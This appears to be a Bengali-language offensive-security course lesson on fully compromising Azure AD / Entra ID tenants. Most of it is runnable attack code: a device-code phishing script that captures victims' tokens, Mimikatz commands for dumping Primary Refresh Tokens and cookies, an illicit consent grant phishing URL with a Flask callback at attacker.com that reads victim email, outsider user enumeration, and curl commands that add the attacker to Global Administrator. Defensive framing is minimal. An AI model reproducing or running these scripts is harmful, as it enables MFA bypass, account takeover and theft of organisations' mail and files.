# ক্লাস ১৭: Azure AD / Entra ID Full Compromise — Device Code, PRT Attack 🌩️

> **লেভেল:** God-Mode | **পূর্বশর্ত:** Azure basics, OAuth/OIDC, AD concepts

---

## 🎯 এই ক্লাসে যা শিখব

- Azure AD / Entra ID architecture
- Device Code Flow phishing (MFA bypass)
- Primary Refresh Token (PRT) abuse
- Pass-the-PRT attack
- Azure AD role escalation
- Microsoft 365 post-exploitation
- Illicit Consent Grant attack

---

## 🏗️ Azure AD Architecture

```
Tenant (Organization)
├── Users & Groups
├── Applications (Enterprise Apps + App Registrations)
├── Devices (Joined, Registered)
├── Roles (Global Admin, etc.)
└── Subscriptions → Resource Groups → Resources

Authentication tokens:
- Access Token      → API access (short-lived 1hr)
- Refresh Token     → New access tokens (longer)
- PRT (Primary Refresh Token) → SSO across devices (device-bound)
- FOCI (Family of Client IDs) → Cross-app refresh
```

---

## 🎣 Device Code Flow Phishing

```python
#!/usr/bin/env python3
# Device Code Flow → MFA bypass, no password needed!
# Victim clicks link → authenticates → attacker gets tokens

import requests
import time

CLIENT_ID = "04b07795-8ddb-461a-bbee-02f9e1bf7b46"  # Azure CLI (public client)
TENANT = "organizations"  # বা target tenant ID

# Step 1: Device code request করুন
device_code_url = f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/devicecode"

resp = requests.post(device_code_url, data={
    "client_id": CLIENT_ID,
    "scope": "openid profile email offline_access https://graph.microsoft.com/.default"
})

data = resp.json()
device_code = data['device_code']
user_code = data['user_code']
verification_uri = data['verification_uri']

print(f"\n{'='*60}")
print(f"[*] Send this message to the VICTIM:")
print(f"\nPLEASE AUTHENTICATE: Go to {verification_uri}")
print(f"Enter code: {user_code}")
print(f"{'='*60}\n")

# Step 2: Poll করুন — victim authenticate করলেই token পাবেন
token_url = f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/token"

print("[*] Waiting for victim to authenticate...")
while True:
    resp = requests.post(token_url, data={
        "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
        "client_id": CLIENT_ID,
        "device_code": device_code
    })

    result = resp.json()

    if "access_token" in result:
        print("\n[+] SUCCESS! Tokens obtained!")
        print(f"[+] Access Token: {result['access_token'][:50]}...")
        print(f"[+] Refresh Token: {result.get('refresh_token', 'N/A')[:50]}...")

        # Victim info
        headers = {"Authorization": f"Bearer {result['access_token']}"}
        me = requests.get("https://graph.microsoft.com/v1.0/me", headers=headers).json()
        print(f"[+] Victim: {me.get('userPrincipalName', 'unknown')}")
        print(f"[+] Display Name: {me.get('displayName', 'unknown')}")
        break
    elif result.get('error') == 'authorization_pending':
        time.sleep(5)
    else:
        print(f"[-] Error: {result}")
        break
```

---

## 🔑 PRT (Primary Refresh Token) Attack

```powershell
# PRT: Device-bound token → SSO সব Microsoft services-এ
# Steal করলে: MFA bypass + all services access!

# Method 1: GetPRT (on victim machine)
# Mimikatz
sekurlsa::cloudap
# বা
dpapi::chrome /in:"C:\Users\victim\AppData\Local\Microsoft\Edge\User Data\Default\Cookies"

# Method 2: ROADtoken (dump PRT via Chrome extension abuse)
# https://github.com/dirkjanm/ROADtoken

# Method 3: Pass-the-PRT (Cookie injection)
# Chrome Debugger Protocol ব্যবহার করুন:
# 1. Edge/Chrome debugging port খুলুন
# 2. x-ms-RefreshTokenCredential cookie set করুন
# 3. login.microsoftonline.com-এ যান → SSO!

# AADInternals দিয়ে PRT ব্যবহার
Import-Module AADInternals

# PRT থেকে access token
$prt = "eyJ0eXAiOiJKV1Q..."  # Stolen PRT
$prtSessionKey = "AAAA..."    # Session key
$context = Get-B64Key $prtSessionKey

$token = Get-UserAccessTokenForResource -Resource "https://graph.microsoft.com" -PRT $prt -Context $context
```

---

## 📋 Illicit Consent Grant Attack

```python
#!/usr/bin/env python3
# Malicious OAuth app তৈরি করুন → victim consent দিলে পূর্ণ access

# Step 1: Azure AD-তে App Registration তৈরি করুন
# Permissions: Mail.Read, Files.Read.All, User.Read.All

# Step 2: Phishing URL তৈরি করুন
TENANT_ID = "common"
CLIENT_ID = "YOUR_MALICIOUS_APP_CLIENT_ID"
REDIRECT_URI = "https://attacker.com/callback"
SCOPES = "https://graph.microsoft.com/Mail.Read https://graph.microsoft.com/Files.Read.All offline_access"

phishing_url = (
    f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/v2.0/authorize?"
    f"client_id={CLIENT_ID}"
    f"&response_type=code"
    f"&redirect_uri={REDIRECT_URI}"
    f"&scope={SCOPES.replace(' ', '%20')}"
    f"&prompt=consent"  # Force consent screen
)

print(f"[*] Send victim this URL:\n{phishing_url}")

# Step 3: Callback handler (Flask)
from flask import Flask, request
import requests

app = Flask(__name__)

@app.route('/callback')
def callback():
    code = request.args.get('code')

    # Authorization code → access + refresh token
    resp = requests.post(
        f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/v2.0/token",
        data={
            'client_id': CLIENT_ID,
            'client_secret': 'YOUR_CLIENT_SECRET',
            'code': code,
            'redirect_uri': REDIRECT_URI,
            'grant_type': 'authorization_code'
        }
    )

    tokens = resp.json()
    print(f"[+] Access Token obtained!")

    # Victim এর emails পড়ুন
    headers = {"Authorization": f"Bearer {tokens['access_token']}"}
    emails = requests.get("https://graph.microsoft.com/v1.0/me/messages", headers=headers).json()

    return "Authentication successful! Thank you."
```

---

## 🔍 Azure AD Enumeration

```powershell
# AADInternals - Best Azure AD attack tool
Install-Module AADInternals -Force
Import-Module AADInternals

# Tenant info (unauthenticated!)
Get-AADIntTenantDetails -Domain "company.com"

# User enumeration (no auth needed!)
Invoke-AADIntUserEnumerationAsOutsider -UserName "james@company.com"

# Post-auth enumeration
# Token দিয়ে connect করুন
$token = Get-AADIntAccessTokenForMSGraph
Get-AADIntUsers | Select UserPrincipalName, DisplayName, Enabled

# Global Admins খুঁজুন
Get-AADIntGlobalAdmins

# Conditional Access Policies দেখুন
Get-AADIntConditionalAccessPolicies

# Service Principals (Apps)
Get-AADIntServicePrincipals | Where-Object { $_.AppRoles -ne $null }
```

---

## ⬆️ Azure AD Privilege Escalation

```bash
# Graph API দিয়ে role assignment করুন
# (যদি User.ReadWrite.All permission থাকে)

ACCESS_TOKEN="eyJ0eXAi..."

# Global Admin role ID খুঁজুন
ROLE_ID=$(curl -s \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  "https://graph.microsoft.com/v1.0/directoryRoles" | \
  python3 -c "import sys,json; roles=json.load(sys.stdin)['value'];
  [print(r['id']) for r in roles if r['displayName']=='Global Administrator']")

# Ourselves কে Global Admin করুন
curl -s -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  "https://graph.microsoft.com/v1.0/directoryRoles/$ROLE_ID/members/\$ref" \
  -d "{\"@odata.id\": \"https://graph.microsoft.com/v1.0/users/OUR_USER_ID\"}"
```

---

## 🛠️ Azure Attack Tools

| Tool             | ব্যবহার                          |
| ---------------- | -------------------------------- |
| **AADInternals** | Azure AD attack Swiss army knife |
| **ROADtools**    | Azure AD reconnaissance          |
| **TokenTactics** | Token manipulation               |
| **GraphRunner**  | Microsoft Graph exploitation     |
| **Stormspotter** | Azure AD BloodHound              |
| **Hawk**         | M365 forensics/IR                |

---

## ✅ চেকলিস্ট

- [ ] Device Code phishing attack lab করেছি
- [ ] Tokens দিয়ে Graph API access করেছি
- [ ] PRT abuse concept বুঝেছি
- [ ] Illicit Consent Grant attack করেছি
- [ ] AADInternals দিয়ে enumeration করেছি
- [ ] Azure AD role escalation বুঝেছি
- [ ] M365 emails/files access করেছি
